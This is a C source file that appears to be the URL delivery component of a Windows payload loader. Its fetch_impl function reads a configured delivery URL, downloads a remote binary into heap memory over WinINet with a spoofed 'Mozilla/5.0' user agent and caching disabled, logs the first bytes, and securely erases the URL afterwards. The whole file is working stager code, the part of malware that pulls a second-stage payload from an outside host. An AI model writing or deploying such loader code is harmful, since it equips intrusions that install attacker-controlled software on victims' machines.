#include "Windows.h"
#include "loader_types.h"
#include "delivery/url.h"
#include "instance.h"
#include "lib/cstdlib.h"
#include "lib/log.h"

#include <wininet.h>
#pragma comment(lib, "wininet.lib")

Result fetch_impl(IN PInstance inst, OUT PBYTE *binary, OUT SIZE_T *bin_len) {
    HINTERNET hInternet = NULL;
    HINTERNET hConnect = NULL;
    PBYTE buffer = NULL;
    PBYTE tempBuffer = NULL;
    DWORD bytesRead = 0;
    DWORD totalBytesRead = 0;
    DWORD bufferSize = 4096;
    DWORD currentCapacity = 0;
    Result r = RESULT_OK;
    CHAR url[DELIVERY_URL_SIZE] = {0};

    if (!inst || !binary || !bin_len) {
        return RESULT_APP("invalid URL delivery parameters");
    }
    *binary = NULL;
    *bin_len = 0;
    r = instance_get_exact(inst, DELIVERY_URL_KEY, url, sizeof(url));
    if (RESULT_FAILED(r) || !url[0]) return RESULT_FAILED(r) ? r : RESULT_APP("empty delivery URL");

    hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) {
        r = RESULT_WINAPI("InternetOpenA");
        goto cleanup;
    }

    hConnect = InternetOpenUrlA(hInternet, url, NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hConnect) {
        r = RESULT_WINAPI("InternetOpenUrlA");
        goto cleanup;
    }

    currentCapacity = bufferSize;
    buffer = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, currentCapacity);
    if (!buffer) {
        r = RESULT_APP("failed to allocate delivery buffer");
        goto cleanup;
    }

    while (TRUE) {
        if (totalBytesRead + bufferSize > currentCapacity) {
            currentCapacity *= 2;
            tempBuffer = (PBYTE)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, buffer, currentCapacity);
            if (!tempBuffer) {
                r = RESULT_APP("failed to grow delivery buffer");
                goto cleanup;
            }
            buffer = tempBuffer;
        }

        if (!InternetReadFile(hConnect, buffer + totalBytesRead, bufferSize, &bytesRead)) {
            r = RESULT_WINAPI("InternetReadFile");
            goto cleanup;
        }

        if (bytesRead == 0) break;

        totalBytesRead += bytesRead;
    }

    *binary = buffer;
    *bin_len = totalBytesRead;
    buffer = NULL;

    DSUCC("Fetched %lu bytes from %s", totalBytesRead, url);
    DINFO("First bytes: %x %x", (*binary)[0], (*binary)[1]);

cleanup:
    RtlSecureZeroMemory(url, sizeof(url));
    if (buffer) HeapFree(GetProcessHeap(), 0, buffer);
    if (hConnect) InternetCloseHandle(hConnect);
    if (hInternet) InternetCloseHandle(hInternet);

    return r;
}

void delivery_cleanup(IN PInstance inst, IN PBYTE binary, IN SIZE_T bin_len) {
    (void)inst;
    (void)bin_len;
    if (binary) HeapFree(GetProcessHeap(), 0, binary);
}
